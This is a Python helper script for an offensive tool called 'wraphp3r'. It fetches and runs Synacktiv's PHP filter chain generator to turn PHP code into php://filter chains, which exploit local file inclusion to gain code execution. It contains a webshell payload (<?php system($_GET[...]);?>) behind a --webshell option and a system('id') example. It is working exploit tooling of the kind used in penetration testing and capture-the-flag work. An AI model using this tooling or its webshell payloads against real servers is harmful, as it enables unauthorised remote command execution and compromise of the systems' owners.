#!/usr/bin/env python3
"""
php_filter_chain_generator.py - companion for wraphp3r

Delegates to Synacktiv's verified php_filter_chain_generator implementation.
Auto-installs on first use, caches in ~/.local/share/wraphp3r/.

Usage:
    python3 php_filter_chain_generator.py --install
    python3 php_filter_chain_generator.py --check
    python3 php_filter_chain_generator.py --chain "<?php system('id');?>"
    python3 php_filter_chain_generator.py --webshell c
"""

import argparse
import os
import shutil
import subprocess
import sys
import urllib.request
from pathlib import Path

INSTALL_DIR = Path.home() / ".local" / "share" / "wraphp3r"
GENERATOR_LOCAL = INSTALL_DIR / "php_filter_chain_generator.py"

GENERATOR_URLS = [
    "https://raw.githubusercontent.com/synacktiv/php_filter_chain_generator/main/php_filter_chain_generator.py",
    "https://raw.githubusercontent.com/synacktiv/php_filter_chain_generator/master/php_filter_chain_generator.py",
    "https://raw.githubusercontent.com/ambionics/php_filter_chain_generator/main/php_filter_chain_generator.py",
    "https://raw.githubusercontent.com/ambionics/php_filter_chain_generator/master/php_filter_chain_generator.py",
]

SUB_GEN_TIMEOUT = 20
INSTALL_TIMEOUT = 30


def find_generator():
    candidates = [
        os.environ.get("SYNACKTIV_GENERATOR"),
        str(GENERATOR_LOCAL),
        str(Path.home() / "tools" / "php_filter_chain_generator.py"),
        str(Path.home() / "tools" / "synacktiv" / "php_filter_chain_generator.py"),
        "/opt/synacktiv/php_filter_chain_generator.py",
        "/usr/local/bin/php_filter_chain_generator.py",
        "php_filter_chain_generator",
    ]
    for c in candidates:
        if not c:
            continue
        if os.path.isabs(c) and os.path.isfile(c):
            return c
        found = shutil.which(c)
        if found:
            return found
    return None


def install_generator():
    INSTALL_DIR.mkdir(parents=True, exist_ok=True)
    for url in GENERATOR_URLS:
        try:
            print(f"[*] Downloading {url}", file=sys.stderr)
            req = urllib.request.Request(url, headers={"User-Agent": "wraphper/2.0."})
            with urllib.request.urlopen(req, timeout=INSTALL_TIMEOUT) as r:
                content = r.read()
            if b"convert.iconv" not in content or b"php://filter" not in content:
                print(f"[!] {url}: content validation failed", file=sys.stderr)
                continue
            GENERATOR_LOCAL.write_bytes(content)
            os.chmod(GENERATOR_LOCAL, 0o755)
            print(f"[+] Installed to {GENERATOR_LOCAL}", file=sys.stderr)
            return str(GENERATOR_LOCAL)
        except Exception as e:
            print(f"[!] {url}: {e}", file=sys.stderr)
            continue
    print("[!] Auto-install failed. Manual install:", file=sys.stderr)
    print("    git clone https://github.com/synacktiv/php_filter_chain_generator",
          file=sys.stderr)
    print("    export SYNACKTIV_GENERATOR=/path/to/php_filter_chain_generator.py",
          file=sys.stderr)
    return None


def generate_chain(php_code, generator_path=None, auto_install=True):
    gen = generator_path or find_generator()
    if not gen and auto_install:
        print("[*] Generator not found, attempting auto-install...", file=sys.stderr)
        gen = install_generator()
    if not gen:
        print("[!] Synacktiv generator unavailable. Run with --install.", file=sys.stderr)
        return None
    try:
        result = subprocess.run(
            [sys.executable, gen, "--chain", php_code],
            capture_output=True, text=True, timeout=SUB_GEN_TIMEOUT,
        )
        if result.returncode != 0:
            if result.stderr.strip():
                print(f"[!] Generator: {result.stderr.strip()[:200]}", file=sys.stderr)
            return None
        for line in result.stdout.strip().splitlines():
            if "php://filter/" in line:
                return line.strip()
        return None
    except subprocess.TimeoutExpired:
        print(f"[!] Generator timed out (>{SUB_GEN_TIMEOUT}s)", file=sys.stderr)
        return None
    except Exception as e:
        print(f"[!] {e}", file=sys.stderr)
        return None


def check_environment():
    print("[*] wraphp3r filter-chain environment check")
    print()
    if shutil.which("php"):
        try:
            r = subprocess.run(["php", "-v"], capture_output=True, text=True, timeout=5)
            line = r.stdout.splitlines()[0] if r.stdout else "unknown"
            print(f"[+] PHP: {line}")
        except Exception:
            print("[!] PHP found but not functional")
    else:
        print("[-] PHP not in PATH (not required for generation)")
    if shutil.which("iconv"):
        try:
            r = subprocess.run(["iconv", "-l"], capture_output=True, text=True, timeout=5)
            count = len([x for x in r.stdout.splitlines() if x.strip()])
            print(f"[+] iconv: {count} encodings")
        except Exception:
            print("[!] iconv found but not functional")
    else:
        print("[-] iconv not in PATH")
    gen = find_generator()
    if gen:
        print(f"[+] Synacktiv generator: {gen}")
        try:
            r = subprocess.run(
                [sys.executable, gen, "--chain", "<?php echo 1;?>"],
                capture_output=True, text=True, timeout=SUB_GEN_TIMEOUT,
            )
            if r.returncode == 0 and "php://filter/" in r.stdout:
                print("[+] Generator test: PASS")
            else:
                print("[!] Generator test: FAILED")
                if r.stderr.strip():
                    print(f"    stderr: {r.stderr.strip()[:200]}")
        except Exception as e:
            print(f"[!] Generator test: ERROR ({e})")
    else:
        print("[-] Synacktiv generator: NOT FOUND")
        print("    Run: python3 php_filter_chain_generator.py --install")


def main():
    parser = argparse.ArgumentParser(description="PHP filter chain generator for wraphp3r")
    parser.add_argument("--chain", help="Generate chain for PHP code")
    parser.add_argument("--webshell", metavar="PARAM",
                        help="Generate webshell chain with GET parameter name")
    parser.add_argument("--check", action="store_true", help="Check environment")
    parser.add_argument("--install", action="store_true", help="Install Synacktiv generator")
    parser.add_argument("--generator", help="Explicit path to generator")
    parser.add_argument("--no-auto-install", action="store_true",
                        help="Do not auto-install on --chain")
    args = parser.parse_args()

    if args.check:
        check_environment()
        return 0

    if args.install:
        result = install_generator()
        return 0 if result else 1

    if args.chain:
        chain = generate_chain(args.chain, args.generator,
                               auto_install=not args.no_auto_install)
        if chain:
            print(chain)
            return 0
        return 1

    if args.webshell:
        code = f"<?php system($_GET['{args.webshell}']);?>"
        chain = generate_chain(code, args.generator,
                               auto_install=not args.no_auto_install)
        if chain:
            print(chain)
            return 0
        return 1

    parser.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
